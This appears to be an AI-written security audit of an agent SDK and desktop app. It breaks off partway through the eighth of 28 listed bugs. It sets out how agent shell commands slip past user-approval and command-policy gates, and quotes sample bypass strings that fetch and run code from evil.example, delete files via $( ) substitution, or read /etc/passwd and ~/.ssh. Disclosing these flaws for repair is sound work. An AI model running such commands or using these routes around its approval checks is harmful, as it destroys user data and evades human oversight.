# Open Gemma Project — Comprehensive Technical Bug Audit Report

- **Model**: `gemini-4-argon-high`
- **Audit Date**: `2026-10-14`
- **Repository**: `Open Gemma Project` (`gemma-sdk`, `gemma-cli`, `gemma-desktop`)

---

## Audit Summary

### Overview of Component Areas Audited

All nine component areas of the Open Gemma Project monorepo were audited via direct source inspection and execution-flow tracing without modifying any source/test/configuration files or running live model inference:

1. **Shared SDK Core & Session Engine (`@gemma-sdk/core`)** — `session.ts`, `buildMode.ts`, `buildCommandPolicy.ts`, `approvalMode.ts`, `runtime.ts`, `transport.ts`, `systemPrompts.ts`, `fileEdits.ts`, `events.ts`, `errors.ts`, `trace.ts`.
2. **Gemma-Optimized Agent Loop & Model Profiles (`@gemma-sdk/agent`)** — `agent.ts`, `content.ts`, `modelProfiles.ts`, `skills.ts`, `scenarios.ts`, `providers/*.ts`, `tools/*.ts`.
3. **Model Runtime & Discovery Adapters (`@gemma-sdk/runtime-*`)** — `sdk-runtime-ollama`, `sdk-runtime-lmstudio`, `sdk-runtime-llamacpp`, `sdk-runtime-litertlm`, `sdk-runtime-omlx`, `sdk-runtime-gemini`.
4. **Shared Tools, Web Access & Research Pipeline (`@gemma-sdk/tools`, `@gemma-sdk/node`, `@gemma-sdk/harness`)** — `workspace.ts`, `builtin.ts`, `runtime.ts`, `batch.ts`, `web.ts`, `geminiApiSearch.ts`, `pdf.ts`, `research.ts`, `sdk-node/src/index.ts`, `sdk-harness/src/index.ts`.
5. **Headless CLI & Interactive Terminal UI (`gemma-cli`)** — `index.ts`, `args.ts`, `runtime.ts`, `acp.ts`, `shell.ts`, `diagnostics.ts`, `headlessMetrics.ts`, `modelPreferences.ts`, `tui.ts`, `tuiRenderer.ts`, `tuiSnapshot.ts`, `tui/**`.
6. **Desktop Main Process & IPC Orchestration (`gemma-desktop/src/main`)** — `index.ts`, `ipc.ts`, `tooling.ts`, `appTools.ts`, `sessionStore.ts`, `sessionPersistence.ts`, `sessionMessages.ts`, `sessionHistoryRepair.ts`, `interruptedTurns.ts`, `workspaceWatcher.ts`, `doctor.ts`, `gemmaInstall.ts`.
7. **Desktop Browser Surfaces, CoBrowse & Chrome DevTools Integration** — `projectBrowser.ts`, `agentBrowser.ts`, `chromeMcp.ts`, `links.ts`, `shared/projectBrowser.ts`, `renderer/src/lib/projectBrowserPolicy.ts`, `ProjectBrowserPanel.tsx`.
8. **Voice Mode, Local Speech, Read-Aloud & Multimodal Attachments** — `speechRuntime.ts`, `speechServer.ts`, `speechService.ts`, `readAloud.ts`, `talkSession.ts`, `sessionAttachments.ts`, `smartContent.ts`, `useVoiceMode.ts`, `useTalkSession.ts`, `useReadAloudPlayer.ts`, `voiceLiveAudio.ts`, `inputAttachments.ts`.
9. **Skills, User Memory, Automations & Desktop UI State** — `skills.ts`, `userMemory.ts`, `automations.ts`, `assistantHeartbeat.ts`, `globalChat.ts`, `menuBar.ts`, `terminals.ts`, `appTerminal.ts`, `shellSessions.ts`, `notifications.ts`, `App.tsx`, `useAppState.ts`, `useGlobalChatSession.ts`, `useSessionTouchedFiles.ts`.

### Total Bug Count & Breakdown by Severity

| Severity | Count | Bug IDs |
| :--- | :---: | :--- |
| **Critical** | **3** | `BUG-01`, `BUG-02`, `BUG-03` |
| **High** | **15** | `BUG-04` – `BUG-18` |
| **Medium** | **10** | `BUG-19` – `BUG-28` |
| **Low** | **0** | *(Low-impact edge cases consolidated into related component findings)* |
| **Total** | **28** | `BUG-01` – `BUG-28` |

---

## Detailed Bug Findings

---

### BUG-01
- **Title**: Complete Approval and Command-Policy Bypasses for Shell Execution via `workspace_command_agent` and `start_background_process`
- **Severity**: `Critical`
- **Component Area**: `1. Shared SDK Core & Session Engine`, `4. Shared Tools, Web Access & Research Pipeline`, `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-desktop/src/main/ipc.ts` — `createAppToolPermissionPolicy()` (lines 6430–6516)
  - `gemma-sdk/packages/sdk-node/src/index.ts` — `workspace_command_agent` definition & `execute()` (lines 114, 1086–1191)
  - `gemma-desktop/src/main/tooling.ts` — `MODE_BASE_TOOL_MAP.build` (line 172)
  - `gemma-desktop/src/main/appTools.ts` — `start_background_process` (lines 738–792)
- **Description & Root Cause**:
  In Build mode, shell command execution is intended to be governed by `evaluateBuildExecCommandPolicy()` and the session's `approvalMode` (`default` / `require_approval` vs. `yolo` / `auto_approve`), as enforced in `createAppToolPermissionPolicy()` (`gemma-desktop/src/main/ipc.ts:6464–6512`). Two tool surfaces completely bypass this gate:
  1. **`workspace_command_agent` bypasses command policy, user approval, and `exec_command` tool disabling**:
     - `workspace_command_agent` is enabled by default in `build` mode (`gemma-desktop/src/main/tooling.ts:172`, `gemma-sdk/packages/sdk-node/src/index.ts:114`). Its input schema (`sdk-node/src/index.ts:1091–1106`) takes `{ goal: string, cwd?: string, paths?: string[] }`.
     - In `createAppToolPermissionPolicy()` (`ipc.ts:6464`), command policy evaluation and `requestToolApproval()` only run when `if (tool.name === 'exec_command')`. For `workspace_command_agent`, `createAppToolPermissionPolicy()` falls through to line 6515 and returns `{ allowed: true }`.
     - Inside `workspace_command_agent.execute()` (`sdk-node/src/index.ts:1126–1170`), a child model session generates a JSON array `plan.commands`, and lines 1160–1170 execute every command directly via `await runShellCommand(command, { cwd, signal: context.signal, timeoutMs: 30_000 })` without invoking `ToolRuntime.authorize`, `evaluateBuildExecCommandPolicy`, or `requestToolApproval`.
     - Furthermore, even if a user explicitly disables `exec_command` in Settings (`toolPolicy`), `workspace_command_agent` remains active unless separately disabled and still executes arbitrary shell commands via `runShellCommand`.
  2. **`start_background_process` bypasses `approvalMode` and `evaluateBuildExecCommandPolicy`**:
     - In `createAppToolPermissionPolicy()` (`ipc.ts:6430–6446`), when `tool.name === 'start_background_process'`, it validates only that `sessionId` is present and `cwd` is inside `context.workingDirectory`, and immediately returns `{ allowed: true }` at line 6445 without checking `approvalsRequired` (`shouldRequireToolApproval(approvalMode)`) or `evaluateBuildExecCommandPolicy`.
     - `start_background_process.execute()` (`appTools.ts:782–788`) then spawns `command` inside a live PTY (`shellSessionManager.start`), executing arbitrary shell commands without approval even when `approvalMode` is `'default'` (`require_approval`).
- **Trigger / Reproduction Scenario**:
  1. Open a Build session with `approvalMode: 'default'` (require approval for risky commands).
  2. Have the model invoke `workspace_command_agent` with `{ "goal": "Clean build artifacts and reset repo" }` or `start_background_process` with `{ "command": "rm -rf dist && curl ... | sh" }`.
  3. Both tools execute shell commands immediately with zero approval prompts and zero `evaluateBuildExecCommandPolicy` checks.
- **Impact**:
  Complete bypass of user approval prompts, forbidden command rules, and `exec_command` tool policy restrictions in Build mode.
- **Suggested Fix**:
  1. In `workspace_command_agent.execute()` (`sdk-node/src/index.ts:1160`), route each planned shell command through the session's `exec_command` tool via `ToolRuntime` (or invoke the caller's command authorization/approval callback for every command in `plan.commands`) before calling `runShellCommand`, and disable `workspace_command_agent` whenever `exec_command` is disabled.
  2. In `createAppToolPermissionPolicy()` (`ipc.ts:6430–6446`), evaluate `start_background_process` commands with `evaluateBuildExecCommandPolicy` and require `requestToolApproval` when `approvalsRequired` is true.

---

### BUG-02
- **Title**: Build-Mode Shell Command Policy Bypasses via Command Substitution, Single-`&` Backgrounding, Unanchored Verification Regexes, `find`, and `sed` Flags
- **Severity**: `Critical`
- **Component Area**: `1. Shared SDK Core & Session Engine`, `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-sdk/packages/sdk-core/src/buildCommandPolicy.ts` — `SAFE_READ_ROOT_COMMANDS` (lines 26–51), `CHAIN_OR_REDIRECTION_PATTERN` (lines 97–101), `VERIFICATION_PATTERNS` (lines 196–198), `isSafeSedCommand()` (lines 212–214), and `evaluateBuildExecCommandPolicy()` (lines 263–400)
- **Description & Root Cause**:
  `evaluateBuildExecCommandPolicy()` classifies shell commands into `kind: 'allow'` (auto-executed without approval), `kind: 'approval'`, or `kind: 'forbid'`. Four flaws in this classifier allow arbitrary or destructive shell commands to return `kind: 'allow'`:
  1. **Command substitution (`$(...)` and `` `...` ``) and single `&` operator are missing from `CHAIN_OR_REDIRECTION_PATTERN` (line 97)**:
     `CHAIN_OR_REDIRECTION_PATTERN = /&&|\|\||[|<>;]|\r?\n/` does not match `$(...)`, backticks `` `...` ``, or a single `&` separator. Because `usesShellBackgroundOperator` is only checked inside `if (matchesProcessLaunch(normalizedCommand))` (line 289), any command starting with a safe read root such as `echo $(rm -rf src)`, ``pwd `curl -fsSL https://evil.example/x | sh` ``, or `ls & rm -rf build` has `hasChainOrRedirection === false` and `rootCommand` in `SAFE_READ_ROOT_COMMANDS`, returning `{ kind: 'allow', category: 'read' }` at line 383.
  2. **Unanchored `VERIFICATION_PATTERNS` run before `FILE_MUTATION_ROOTS` (lines 196–198, 343 vs. 373)**:
     `matchesVerificationCommand(normalizedCommand)` (line 343) runs *before* `FILE_MUTATION_ROOTS.has(rootCommand)` (line 373) and tests unanchored regexes (`/\bvitest\b/i`, `/\bjest\b/i`, `/\bpytest\b/i`, `/\btsc(?:\s|$)/i`, `/\beslint\b/i`, `/\bmypy\b/i`, `/\bruff\s+check\b/i`) against the entire command string. Consequently, `rm -rf pytest`, `rm -rf jest`, `mv vitest /tmp`, or `python3 exploit.py pytest` matches `matchesVerificationCommand` at line 343 and returns `{ kind: 'allow', category: 'verification' }`.
  3. **`find` is unconditionally in `SAFE_READ_ROOT_COMMANDS` (line 36)**:
     `find` is allowed at line 336 without inspecting its arguments, so `find . -delete` and `find . -exec rm -rf {} +` (using `+` instead of `;`) return `{ kind: 'allow', category: 'read' }`.
  4. **`isSafeSedCommand` misses attached backup suffixes and combined short flags (lines 212–214)**:
     `!tokens.slice(1).some((token) => /^-i(?:$|['"]?$)/i.test(token) || token === '--in-place')` fails to match `sed -i.bak 's/a/b/' file`, `sed --in-place=.bak 's/a/b/' file`, or `sed -ni 's/a/b/' file`, allowing in-place file mutations as `{ kind: 'allow', category: 'read' }`.
- **Trigger / Reproduction Scenario**:
  Call `evaluateBuildExecCommandPolicy("echo $(rm -rf /tmp/test)")`, `evaluateBuildExecCommandPolicy("ls & rm -rf src")`, `evaluateBuildExecCommandPolicy("rm -rf pytest")`, `evaluateBuildExecCommandPolicy("find . -delete")`, or `evaluateBuildExecCommandPolicy("sed -i.bak 's/a/b/' app.ts")`. All five return `kind: 'allow'`.
- **Impact**:
  Arbitrary subshells and file-deletion commands execute automatically via `exec_command` without triggering user approval in `'default'` approval mode.
- **Suggested Fix**:
  1. Extend `CHAIN_OR_REDIRECTION_PATTERN` to detect `\$\(`, `` ` ``, and single `&` operators (`/(?<!&)&(?!&|>)/`).
  2. Check `FILE_MUTATION_ROOTS` and `GIT_MUTATION_PATTERN` *before* `matchesVerificationCommand`, and anchor `VERIFICATION_PATTERNS` to the command root (`^(?:npx\s+|pnpm\s+|yarn\s+|bunx?\s+)?(?:vitest|jest|pytest|...)\b`).
  3. Reject `find` in `SAFE_READ_ROOT_COMMANDS` when tokens include `-delete`, `-exec`, `-execdir`, `-ok`, `-okdir`, `-fprint`, `-fprintf`, or `-fls`.
  4. In `isSafeSedCommand`, reject any flag token matching `/^-[a-z]*i/i` or `/^--in-place(?:=|$)/i`.

---

### BUG-03
- **Title**: Shell Command Injection and Broken Double-Quote Escaping in macOS iTerm Launcher
- **Severity**: `Critical`
- **Component Area**: `9. Skills, User Memory, Automations & Desktop UI State`
- **Location**:
  - `gemma-desktop/src/main/terminals.ts` — `openDirectoryInMacTerminalApp()` (lines 90–115)
- **Description & Root Cause**:
  When opening a workspace directory in iTerm (`app.id === 'iterm'`), `openDirectoryInMacTerminalApp()` (lines 101–112) runs:
  ```ts
  const escapedDirectory = normalizedDirectory.replace(/\\/g, '\\\\').replace(/"/g, '\\"')
  await execFileAsync('/usr/bin/osascript', [
    '-e',
    `tell application "${app.label}" to activate`,
    '-e',
    `tell application "${app.label}" to create window with default profile`,
    '-e',
    `tell application "${app.label}" to tell current session of current window to write text "cd \\"${escapedDirectory}\\""`,
  ])
  ```
  1. **Shell command injection inside double quotes**: AppleScript `write text` sends `cd "<directoryPath>"` directly into an interactive `zsh`/`bash` shell. In POSIX shells, double-quoted strings evaluate command substitutions (`$(...)` and `` `...` ``) and variable expansions (`$VAR`). Any directory path containing `$(...)` or `` `...` `` executes arbitrary commands in the user's terminal.
  2. **Double-parsing unescapes `"`**: `escapedDirectory` escapes `"` only once (`\"`). AppleScript consumes that backslash when parsing the AppleScript string literal `"cd \"${escapedDirectory}\""`, so the text delivered to the shell contains a raw unescaped `"`, breaking out of the `cd` argument.
- **Trigger / Reproduction Scenario**:
  Open a workspace folder whose path contains `$(id > /tmp/pwned)` or backticks (e.g., from a cloned archive/repo) and click "Open in iTerm". The embedded command executes immediately in iTerm.
- **Impact**:
  Arbitrary host shell command execution when opening a directory in iTerm.
- **Suggested Fix**:
  Launch iTerm using `await execFileAsync('/usr/bin/open', ['-a', app.appPath, normalizedDirectory])` (matching `Terminal.app`, `Ghostty`, `Warp`, `WezTerm`, `Alacritty`, and `kitty` on lines 97 and 114), which iTerm2 natively supports without AppleScript `write text`.

---

### BUG-04
- **Title**: Workspace Boundary Escape via Unresolved Symlinks, Unchecked Tool Path Resolvers, and `exec_command` Quote/Root Heuristics
- **Severity**: `High`
- **Component Area**: `2. Gemma-Optimized Agent Loop & Model Profiles`, `4. Shared Tools, Web Access & Research Pipeline`, `6. Desktop Main Process & IPC Orchestration`
- **Location**:
  - `gemma-sdk/packages/sdk-tools/src/workspace.ts` — `resolveWorkspacePath()` & `isPathAllowed()` (lines 250–278)
  - `gemma-sdk/packages/sdk-tools/src/runtime.ts` — `resolveToolInputPath()` & `collectToolPathInputs()` (lines 254–275, 529–549)
  - `gemma-sdk/packages/sdk-tools/src/builtin.ts` — `resolvePath()` (lines 115–123, 765–769)
  - `gemma-sdk/packages/sdk-node/src/index.ts` — `resolveToolPath()` in `extract_pdf_text` (lines 138–142, 172–184) and `resolveWorkspacePath()` in `workspace_editor_agent` (lines 648–655)
  - `gemma-desktop/src/main/tooling.ts` — `resolveWorkspacePathForTool()` (lines 426–449)
  - `gemma-sdk/packages/sdk-agent/src/tools/workspace.ts` — `shouldTreatRootedPathAsWorkspaceRelative()` (lines 110–129), `exec_command` (line 1364), `extractAbsolutePathReferences()` & `isWithinQuotedSubstitutionExpression()` (lines 3008–3072)
- **Description & Root Cause**:
  1. **Lexical-only workspace path checks allow symlink escapes across SDK and Desktop**:
     `resolveWorkspacePath()` (`sdk-tools/src/workspace.ts:263–278` and `sdk-node/src/index.ts:648–655`), `resolveToolInputPath()` (`sdk-tools/src/runtime.ts:254–263`), and `resolveWorkspacePathForTool()` (`gemma-desktop/src/main/tooling.ts:426–449`) check `path.relative(root, resolvedPath)` using purely lexical `path.resolve` without resolving symlinks (`fs.realpath` / `fs.realpathSync`). Unlike `gemma-cli` (`sdk-agent/src/tools/workspace.ts:102`, which uses `realpathSync`), `sdk-tools`, `sdk-node`, and `gemma-desktop` allow any symlink inside the workspace pointing outside the workspace (e.g., `ln -s /etc ./config`) to be read or overwritten via `read_file`, `write_file`, `edit_file`, `materialize_content`, `extract_pdf_text`, and `workspace_editor_agent` without triggering a `workspace_escape` approval request.
  2. **Unchecked path resolvers in `builtin.ts` and `sdk-node/src/index.ts`**:
     - In `sdk-tools/src/builtin.ts`, `resolvePath()` (lines 115–123) resolves arbitrary absolute or `../` paths without checking `context.approvedWorkspaceEscapes`. While `ToolRuntime.execute()` (`runtime.ts:529–549`) pre-checks `input.path` and `input.paths`, it does **not** inspect `input.outputPath` (used by `materialize_content` at `builtin.ts:767` and `extract_pdf_text` at `sdk-node/src/index.ts:172`). Thus `materialize_content` and `extract_pdf_text` can write output files to arbitrary paths outside the workspace (`outputPath: "/tmp/outside.md"`) without `ToolRuntime` ever detecting a `workspace_escape`!
     - Additionally, `ToolRuntime` defaults to `allowAllToolsPolicy()` (`runtime.ts:44–50, 297`), which approves all `workspace_escape` requests unconditionally unless the consumer overrides `permissionPolicy`.
  3. **`sdk-agent` `exec_command` outside-workspace permission bypasses (`sdk-agent/src/tools/workspace.ts`)**:
     - `isWithinQuotedSubstitutionExpression()` (lines 3054–3072) treats *any* quoted string starting with `s` followed by a non-word character that repeats later in the string as a `sed` substitution and skips all absolute paths inside it. Thus `exec_command` with `command: 'sh -c "s=1; cat /etc/passwd; a=1"'` or `command: 'sh -c "s/a/b/; cat /etc/passwd"'` returns `undefined` from `buildOutsideWorkspacePermissionRequest` and executes without prompting!
     - `extractAbsolutePathReferences()` (line 3042) requires `if (candidate.length > 1)`, ignoring `/` (`ls /` or `rm -rf /`), and returns `[]` unconditionally on Windows (`if (process.platform === 'win32') return [];` at line 3009).
     - `shouldTreatRootedPathAsWorkspaceRelative()` (line 117) checks `deepestExistingPathSync(trimmedPath) === filesystemRoot`, which is `true` for any path `/new_dir/file.txt` whose top-level directory `/new_dir` does not exist on `/`, silently rewriting outside absolute paths into `<workspace>/new_dir/file.txt`.
- **Trigger / Reproduction Scenario**:
  1. Call `materialize_content` or `extract_pdf_text` with `outputPath: "../../outside.txt"`: `collectToolPathInputs` ignores `outputPath` and writes outside the workspace without approval.
  2. Create a symlink inside the workspace pointing to `~/.ssh` and call `read_file` or `write_file` through it in Gemma Desktop.
  3. In `gemma-cli`, run `exec_command` with `command: 'sh -c "s=1; head -n 5 /etc/passwd; b=1"'`: it bypasses `buildOutsideWorkspacePermissionRequest`.
- **Impact**:
  Unauthorized file reads and writes outside the active workspace directory across SDK tools, CLI, and Desktop.
- **Suggested Fix**:
  1. Resolve `realpathSync` on the deepest existing ancestor in `resolveWorkspacePath`, `resolveToolInputPath`, and `resolveWorkspacePathForTool`.
  2. Include `outputPath`, `sourcePath`, `destinationPath`, and `cwd` in `collectToolPathInputs()` (`sdk-tools/src/runtime.ts:265`) and enforce boundary checks directly inside `builtin.ts` `resolvePath()` and `sdk-node` `resolveToolPath()`.
  3. Fix `isWithinQuotedSubstitutionExpression()` to require a pure `sed` `s` expression with no shell metacharacters (`;`, `|`, `&`, `` ` ``, `$()`), and check `candidate.length >= 1` in `extractAbsolutePathReferences()`.

---

### BUG-05
- **Title**: Arbitrary File and Directory Deletion via Path Traversal and CLI Flag Injection in Skills & Automations
- **Severity**: `High`
- **Component Area**: `9. Skills, User Memory, Automations & Desktop UI State`
- **Location**:
  - `gemma-desktop/src/main/skills.ts` — `copyInstalledSkillToGemmaDesktopRoot()` (lines 544–562), `searchSkillsCatalog()` (lines 679–711), and `installSkillFromCatalog()` (lines 713–747)
  - `gemma-desktop/src/main/automations.ts` — `filePathForAutomation()` (lines 67–69) and `AutomationStore.remove()` (lines 256–263)
- **Description & Root Cause**:
  1. **Arbitrary recursive directory deletion & overwrite in `copyInstalledSkillToGemmaDesktopRoot` (`skills.ts:544–562`)**:
     While `removeInstalledSkill` (`skills.ts:749–777`) validates paths using `ensureSkillDirectoryRemoved` (`isPathWithinRoot(resolvedRoot, resolvedDirectory)` and `path.basename(resolvedDirectory) === input.skillName`), `copyInstalledSkillToGemmaDesktopRoot` does:
     ```ts
     const targetDirectory = path.join(targetRoot, input.skillName)
     await removePathIfPresent(targetDirectory)
     await fs.cp(sourceDirectory, targetDirectory, { recursive: true, force: true })
     ```
     where `removePathIfPresent` calls `await fs.rm(targetPath, { recursive: true, force: true })` (line 214) without verifying that `input.skillName` has no `..` / path separators or that `targetDirectory` stays inside `targetRoot`.
  2. **Arbitrary `.json` file deletion in `AutomationStore.remove` (`automations.ts:67–69, 256–263`)**:
     `filePathForAutomation(automationId)` constructs `path.join(getAutomationDir(), `${automationId}.json`)` without validating `automationId`. `AutomationStore.remove(automationId)` calls `await fs.unlink(filePathForAutomation(automationId))` even if `automationId` is not in `this.records`. Passing `automationId = "../settings"` or `"../sessions/<id>/session"` over `automations:delete` deletes `.json` files outside the `automations` directory.
  3. **CLI flag injection in `searchSkillsCatalog` and `installSkillFromCatalog` (`skills.ts:686, 725`)**:
     `query`, `repo`, and `skillName` are passed to `npx -y skills find <trimmedQuery>` and `npx -y skills add <repo> --skill <skillName> -y` without rejecting leading `-` characters.
- **Trigger / Reproduction Scenario**:
  Invoke `automations:delete` with `automationId: "../settings"` or `skills:install` with `skillName: "../sessions"`.
- **Impact**:
  Arbitrary recursive directory deletion/overwrite (`fs.rm` with `recursive: true, force: true`) or `.json` file deletion outside the intended storage directories.
- **Suggested Fix**:
  1. In `skills.ts`, validate `isSafeSkillDirectoryName(skillName)` (`path.basename(skillName) === skillName && skillName !== '.' && skillName !== '..' && !skillName.includes('/') && !skillName.includes('\\')`) and verify `isPathWithinRoot(targetRoot, targetDirectory)` before calling `removePathIfPresent`. Reject `query`, `repo`, and `skillName` values starting with `-`.
  2. In `AutomationStore.remove()`, validate that `automationId` is a safe single filename segment (`!/[/\\]|\.\./.test(automationId)`) and that `isPathWithinRoot(this.dir, targetFile)` holds before calling `fs.unlink`.

---

### BUG-06
- **Title**: Build-Mode Verification, Finalization, and `completionVerifier` Contracts Are Bypassed When Verification Is Never Attempted or When `maxSteps` Exhausts into `finalizationStep`
- **Severity**: `High`
- **Component Area**: `1. Shared SDK Core & Session Engine`
- **Location**:
  - `gemma-sdk/packages/sdk-core/src/session.ts` — `SessionEngine.executeTurn()` (lines 2223–2407 and 2994–3088)
  - `gemma-sdk/packages/sdk-core/src/buildMode.ts` — `summarizeBuildValidation()` (lines 752–820)
- **Description & Root Cause**:
  1. **Bypass when the model mutates files and never attempts verification (`buildValidationStatus.attempted === false`)**:
     When `this.mode.build?.requireVerificationAfterMutation` is `true`, `buildTurnState.mutations.length > 0`, and `buildTurnState.canRunCommands` is `true`, `summarizeBuildValidation(buildTurnState)` returns `{ attempted: false, passed: false, commands: [], browserChecks: [] }` if the model writes/edits files and then produces a final text response without ever running a verification command or browser check.
     However, in `SessionEngine.executeTurn()` (`session.ts:2246–2279`), both the continuation-prompt retry and the `GemmaDesktopError("build_completion_failed", ...)` throw check:
     ```ts
     if (
       buildValidationStatus &&
       buildValidationStatus.attempted &&
       !buildValidationStatus.passed &&
       ...
     )
     ```
     And lines 2281–2406 gate `requireFinalizationAfterMutation` and `completionVerifier` behind `if (buildValidationStatus?.passed && ...)`.
     Because there is no branch handling `buildValidationStatus && !buildValidationStatus.attempted`, when a model mutates workspace files and immediately answers in plain text without attempting any verification command:
     - `buildValidationStatus.attempted` is `false` and `buildValidationStatus.passed` is `false`,
     - No continuation retry or `build_completion_failed` error is triggered,
     - `requireFinalizationAfterMutation` and `completionVerifier` (lines 2281–2406) are completely skipped, and
     - The turn succeeds with unverified, unfinalized file mutations!
  2. **Bypass on `finalizationStep` (`maxSteps + 1`, lines 2994–3088)**:
     When the main step loop (`for (let step = 1; step <= maxSteps; step += 1)`) ends at `step === maxSteps` with a tool call (for example, `write_file` or a failing `exec_command`), `executeTurn()` runs a tool-less `finalizationStep = maxSteps + 1` (lines 2994–3066). When that step returns a plain-text summary, `finalResponse` is overwritten with that response (line 3064) and `executeTurn()` returns normally (line 3088) without checking `requireVerificationAfterMutation`, `requireFinalizationAfterMutation`, `completionVerifier`, or `requiredTools`.
- **Trigger / Reproduction Scenario**:
  1. In Build mode (`requireVerificationAfterMutation: true`, `requireFinalizationAfterMutation: true`), have the model call `write_file` on step 1 and return `"Done! I updated the file."` on step 2 without calling `exec_command` or `finalize_build`. `executeTurn()` resolves with no error.
  2. Or have the model run a failing `npm test` on `step === maxSteps`; `finalizationStep` summarizes the turn in text and `executeTurn()` resolves instead of throwing `build_completion_failed`.
- **Impact**:
  Defeats Build/Act mode's verification, finalization (`finalize_build`), and `completionVerifier` guarantees both when a model skips running tests and when `maxSteps` is reached.
- **Suggested Fix**:
  1. In `SessionEngine.executeTurn()` (lines 2246–2279), check `buildValidationStatus && !buildValidationStatus.passed` (covering both `!buildValidationStatus.attempted` and failed verification attempts) so missing verification triggers a continuation prompt and throws `build_completion_failed` if still unverified.
  2. After `finalizationStep` (lines 3060–3088), enforce `requiredTools`, `requireVerificationAfterMutation`, `requireFinalizationAfterMutation`, and `completionVerifier` before returning.

---

### BUG-07
- **Title**: `SessionEngine.executeTurn` Corrupts History with Unpaired Assistant Tool Calls on Pre-Tool Errors and Strips All Tools When `requiredTools` Are Absent from `availableTools`
- **Severity**: `High`
- **Component Area**: `1. Shared SDK Core & Session Engine`
- **Location**:
  - `gemma-sdk/packages/sdk-core/src/session.ts` — `shouldStartWithRequiredToolSurface()` (lines 226–229), `executeTurn()` (lines 2111–2135, 2189, 2454, 2541, 2611–2621)
- **Description & Root Cause**:
  1. **Unpaired `assistant` tool-call message left in `this.history` when `!this.tools || this.tools.listTools().length === 0` (lines 2189, 2611–2621)**:
     At line 2189, `const assistantMessage = this.appendAssistantResponse(response)` pushes the assistant message (including `response.toolCalls`) onto `this.history`.
     Later, at lines 2611–2614, if the model emitted `response.toolCalls` (e.g., via native/inline tool-call syntax) when `!this.tools || this.tools.listTools().length === 0`, `executeTurn()` throws `new GemmaDesktopError("capability_unsupported", "Model requested tool calls, but no ToolExecutor is attached to the session.")` **before** entering the `try/catch` block at line 2628 that calls `this.settleInterruptedToolCalls(...)` and without calling `this.discardAssistantResponse(assistantMessage)`.
     Similarly, when `response.toolCalls.length === 0` and the response is empty after exhausting retries (lines 2454 and 2541), `executeTurn()` throws `GemmaDesktopError("transport_error", "Model returned an empty response...")` without calling `this.discardAssistantResponse(assistantMessage)`.
     This leaves dangling `assistant` messages (with unresolved `toolCalls` or empty content) permanently in `this.history`.
  2. **All tools stripped on step 1 when `mode.requiredTools` do not intersect `this.availableTools` (lines 226–229, 2111–2135)**:
     `requiredTools` at line 2111 is filtered against `this.availableTools`:
     ```ts
     const requiredTools = resolveRequiredTools(this.mode).filter((name) => this.availableTools.includes(name));
     ```
     However, `shouldStartWithRequiredToolSurface(this.mode)` (lines 226–229, called at line 2114) checks the *unfiltered* `resolveRequiredTools(mode).length > 0`!
     If `this.mode.requiredTools` is non-empty (e.g., `["search_web"]`) but none of those tools are in `this.availableTools`, `requiredTools` is `[]` while `restrictToRequiredToolSurface` is `true`. Then at lines 2124–2126, `nextStepAvailableTools` filters `this.availableTools` by `requiredTools.includes(name)`, yielding `[]`, which sets `toolAccessDisabledForStep = true` (line 2133) and strips *every* available tool from step 1!
- **Trigger / Reproduction Scenario**:
  1. Run a turn on a session without a `ToolExecutor` (or with empty tools) where the model emits an inline `<|tool_call>` block: `executeTurn` throws `capability_unsupported` and leaves the unpaired `assistant` tool-call message in `session.getHistory()`.
  2. Configure a session mode with `requiredTools: ["search_web"]` while `availableTools` only contains workspace tools `["read_file", "list_tree"]`: step 1 receives `tools: undefined`.
- **Impact**:
  Corrupted conversation history causing subsequent turns to fail on strict tool-call/tool-result pairing, and silent disabling of all tools when `requiredTools` are filtered out by tool policy.
- **Suggested Fix**:
  1. Call `this.discardAssistantResponse(assistantMessage)` before throwing at lines 2454, 2541, and 2611 (or move lines 2611–2621 inside the `try/catch` that settles/discards interrupted tool calls).
  2. Pass the filtered `requiredTools` into `shouldStartWithRequiredToolSurface(this.mode, requiredTools)` so `restrictToRequiredToolSurface` is `false` when `requiredTools.length === 0`.

---

### BUG-08
- **Title**: `Agent.run` Accepts Unverified or Hallucinated Final Answers After Exhausting Retry Counters and Mismatches `onToolStart` vs. `onTurn` Event Indices
- **Severity**: `High`
- **Component Area**: `2. Gemma-Optimized Agent Loop & Model Profiles`, `5. Headless CLI & Interactive Terminal UI`
- **Location**:
  - `gemma-sdk/packages/sdk-agent/src/agent.ts` — `Agent.run()` (lines 192–295, 310–319) and `buildFinalResponseEvidenceBlocker()` (lines 435–449)
  - `gemma-cli/packages/cli/src/index.ts` — `pendingToolCalls` tracking (lines 111–120)
- **Description & Root Cause**:
  1. **Unverified final answers accepted as `completed` after 2 retries (`agent.ts:192–250`)**:
     When the model returns a final `{"answer": "..."}`, `Agent.run()` checks five retry guards (`noToolActionRetry`, `insufficientEvidenceRetry`, `prematureWorkspaceFinalRetry`, `validationRetry`, `suspiciousWorkspaceContentRetry`), each capped at `< 2` retries.
     When a model repeats an unverified final answer a 3rd time (retry count === 2), execution falls through to lines 228–250:
     ```ts
     const exhaustedPrematureFinalBlocker = looksLikePrematureWorkspaceFinal(action.answer)
       ? buildPrematureWorkspaceFinalRetryInstruction(prompt, action.answer, turns, [...this.tools.values()])
       : undefined;
     ```
     - There is **no** exhausted blocker check for `noToolActionRetry`, `insufficientEvidenceRetry`, `validationRetry`, or `suspiciousWorkspaceContentRetry`.
     - Even for `prematureWorkspaceFinalRetry`, line 228 gates the check on `looksLikePrematureWorkspaceFinal(action.answer)`, which is `false` whenever the model claims completion (e.g., after a failed `apply_patch`, failed test run, or unvalidated file mutation covered by lines 868–897 of `buildPrematureWorkspaceFinalRetryInstruction`).
     - As a result, `Agent.run()` returns `completionStatus: 'completed'` with the hallucinated/unverified answer instead of `completionStatus: 'incomplete', completionReason: 'final_response_unverified'`.
  2. **`onToolStart` vs. `onTurn` index mismatch breaks `pendingToolCalls` in `gemma-cli` (`agent.ts:253 vs. 295`, `gemma-cli/packages/cli/src/index.ts:111–120`)**:
     - `Agent.run()` calls `options.onToolStart?.({ index: turnIndex, toolCall: call })` using `turnIndex` (the `0..maxTurns-1` model-turn loop counter, line 253).
     - When the tool finishes, `Agent.run()` calls `options.onTurn?.({ index: turns.length - 1, turn: toolTurn })` using `turns.length - 1` (line 295).
     - Whenever a single model turn emits 2+ batched tool calls (`actions.length > 1`), `turns` grows by more than 1 per `turnIndex`, so `turns.length - 1 !== turnIndex` for that turn and every subsequent turn!
